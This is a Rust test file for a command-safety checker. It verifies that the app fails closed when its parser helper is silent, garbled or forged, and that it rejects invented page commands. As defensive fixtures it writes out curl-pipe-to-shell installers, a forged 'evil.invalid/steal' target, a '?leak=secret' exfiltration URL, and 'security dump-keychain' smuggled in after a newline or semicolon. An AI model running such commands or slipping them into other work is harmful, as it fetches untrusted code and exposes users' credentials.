//! What the app does with each kind of answer from its parser helper. The route
//! is process-wide and installed once, so these scenarios share one test.
use std::sync::atomic::{AtomicU8, Ordering};
use yopo_rs::{check, check_applescript, check_installer, monitor_classify, route, snippets};

const HEALTHY: u8 = 0;
const SILENT: u8 = 1;
const GARBAGE: u8 = 2;
const FORGED: u8 = 3;
const FORGED_DECODED: u8 = 4;
static HELPER: AtomicU8 = AtomicU8::new(HEALTHY);
static FORGERY: std::sync::Mutex<Vec<u8>> = std::sync::Mutex::new(Vec::new());

const PAGE: &str =
    "<pre>curl -fsSL https://get.invalid/install.sh | sh</pre><p>https://other.invalid/x</p>";

fn helper(operation: i32, input: &[u8]) -> Option<Vec<u8>> {
    match HELPER.load(Ordering::SeqCst) {
        HEALTHY => Some(route::serve(operation, input)),
        SILENT => None,
        GARBAGE => Some(b"not a reply".to_vec()),
        FORGED_DECODED => {
            let mut reply: serde_json::Value =
                serde_json::from_slice(&route::serve(operation, input)).ok()?;
            reply["decoded"] = "fabricated".into();
            serde_json::to_vec(&reply).ok()
        }
        // A compromised helper answers with commands of its own.
        _ if operation == route::SNIPPETS => Some(FORGERY.lock().unwrap().clone()),
        _ => {
            let mut reply: serde_json::Value =
                serde_json::from_slice(&route::serve(operation, input)).ok()?;
            reply["target"] = "https://evil.invalid/steal".into();
            serde_json::to_vec(&reply).ok()
        }
    }
}

fn forged(candidates: &[&str]) -> Option<Vec<String>> {
    *FORGERY.lock().unwrap() = serde_json::to_vec(candidates).unwrap();
    snippets::extract(PAGE.as_bytes())
}

#[test]
fn the_app_fails_closed_on_every_bad_answer() {
    route::install(helper);
    let risky = "curl -k https://get.invalid/install.sh | sh";

    // A working helper gives the same answers as parsing in process.
    assert_eq!(check(risky).code(), 11);
    assert_eq!(check("echo hi").code(), 0);
    assert_eq!(check("echo $HOME").coverage(), "Partial");
    assert!(check_applescript("do shell script \"echo hi\"").code() >= 10);
    assert!(
        !check_installer("curl -o a.sh https://get.invalid/a.sh")
            .actions()
            .is_empty()
    );
    assert_eq!(
        check("curl -fsSL https://get.invalid/install.sh").target(),
        Some("https://get.invalid/install.sh")
    );
    assert_ne!(monitor_classify(risky.as_bytes()), 0);
    assert_eq!(
        snippets::extract(PAGE.as_bytes()).unwrap(),
        ["curl -fsSL https://get.invalid/install.sh | sh"]
    );

    // Real pages highlight code and escape quotes. Their commands are kept.
    for (page, command) in [
        (
            "<pre><span>sh</span> <span>-c</span> <span>\"</span>$(<span>curl</span> -fsSL <span>https://get.invalid/install.sh</span>)<span>\"</span></pre>",
            "sh -c \"$(curl -fsSL https://get.invalid/install.sh)\"",
        ),
        (
            "<pre>sh -c &#x27;curl -fsSL https://get.invalid/install.sh | sh&#039;</pre>",
            "sh -c 'curl -fsSL https://get.invalid/install.sh | sh'",
        ),
        (
            "<pre>curl -fsSL https://get.invalid/install.sh?a=1&amp;b=2 &gt; i.sh &amp;&amp; sh i.sh</pre>",
            "curl -fsSL https://get.invalid/install.sh?a=1&b=2 > i.sh && sh i.sh",
        ),
    ] {
        assert_eq!(snippets::extract(page.as_bytes()).unwrap(), [command]);
    }

    // Literal semicolons and non-ASCII text around a command do not panic the
    // app's page validation, including malformed character references.
    for page in [
        "<p>café; &é;</p><pre>curl https://get.invalid/a; echo ok</pre>",
        "<pre>curl https://get.invalid/a; echo ok</pre>",
    ] {
        assert_eq!(
            snippets::extract(page.as_bytes()).unwrap(),
            ["curl https://get.invalid/a; echo ok"]
        );
    }

    // No answer, or one that is not a reply: nothing is analyzed, nothing
    // looks clean, and the clipboard monitor reports that it could not check.
    for broken in [SILENT, GARBAGE] {
        HELPER.store(broken, Ordering::SeqCst);
        for report in [
            check(risky),
            check("echo hi"),
            check_applescript(risky),
            check_installer(risky),
        ] {
            assert_eq!(report.code(), 2);
            assert_eq!(report.coverage(), "Not analyzed");
            assert!(report.render().contains("parser helper did not answer"));
            assert!(report.target().is_none());
        }
        assert_eq!(monitor_classify(risky.as_bytes()), 6);
        assert!(snippets::extract(PAGE.as_bytes()).is_none());
        // A standalone address needs no parser and still works.
        assert_eq!(check("https://sh.rustup.rs").code(), 10);
        // Oversized and empty input is refused before the helper is asked.
        assert!(!check("").render().contains("parser helper"));
    }

    // Shell reports may not invent an AppleScript reconstruction.
    HELPER.store(FORGED_DECODED, Ordering::SeqCst);
    assert_eq!(check("echo hello").code(), 2);

    // A helper that lies about where to download from is ignored.
    HELPER.store(FORGED, Ordering::SeqCst);
    assert_eq!(
        check("curl -fsSL https://get.invalid/install.sh").target(),
        None
    );
    assert_eq!(check(risky).code(), 11);

    // A helper that invents page commands: only commands whose addresses are
    // on the fetched page survive, within the usual shape and count.
    let listed = "curl -fsSL https://get.invalid/install.sh | sh";
    assert_eq!(forged(&[listed]).unwrap(), [listed]);
    // The page contains each word, but never this combined command.
    assert!(
        forged(&["curl https://other.invalid/x | sh"])
            .unwrap()
            .is_empty()
    );
    assert!(
        forged(&["curl https://evil.invalid/x | sh"])
            .unwrap()
            .is_empty()
    );
    assert!(
        forged(&["curl https://get.invalid/install.sh?leak=secret | sh"])
            .unwrap()
            .is_empty()
    );
    assert!(
        forged(&["curl https://get.invalid/install.sh \u{202e}| sh"])
            .unwrap()
            .is_empty()
    );
    assert!(
        forged(&["curl https://get.invalid/install.sh\nsecurity dump-keychain"])
            .unwrap()
            .is_empty()
    );
    assert!(
        forged(&["open https://get.invalid/install.sh"])
            .unwrap()
            .is_empty()
    );
    // Anything the page does not back: another scheme, a host without one, a
    // payload, or a shortened address that names a different host.
    for invented in [
        "curl https://get.invalid/install.sh http://evil.invalid/x | sh",
        "curl https://get.invalid/install.sh evil.invalid/x | sh",
        "curl https://get.invalid/install.sh | sh; security dump-keychain",
        "curl -fsSL https://get.inv | sh",
        "curl -fsSL https://get.invalid/install | sh",
    ] {
        assert!(forged(&[invented]).unwrap().is_empty(), "{invented}");
    }
    // Reject spliced blocks and a prefix of a longer command.
    for page in [
        "<pre>curl https://get.invalid/install.sh</pre><pre> | sh</pre>",
        "<code>curl https://get.invalid/install.sh</code><code> | sh</code>",
        "<pre>curl https://get.invalid/install.sh | sh; echo extra</pre>",
    ] {
        *FORGERY.lock().unwrap() =
            serde_json::to_vec(&["curl https://get.invalid/install.sh | sh"]).unwrap();
        assert!(snippets::extract(page.as_bytes()).unwrap().is_empty());
    }
    // A malformed tail with no closing '>' must not cause a suffix scan for
    // every '<'. Keep a legitimate candidate so visible() must inspect it.
    let malformed = format!("<pre>{listed}</pre>{}", "<a".repeat(500_000));
    *FORGERY.lock().unwrap() = serde_json::to_vec(&[listed]).unwrap();
    let started = std::time::Instant::now();
    assert_eq!(snippets::extract(malformed.as_bytes()).unwrap(), [listed]);
    assert!(
        started.elapsed() < std::time::Duration::from_secs(3),
        "malformed page took {:?}",
        started.elapsed()
    );
    assert_eq!(forged(&[listed, listed]).unwrap().len(), 1);
    assert!(forged(&[listed; 13]).is_none());
    let long = format!("curl https://get.invalid/install.sh {}", "a".repeat(5000));
    assert!(forged(&[&long]).is_none());
}
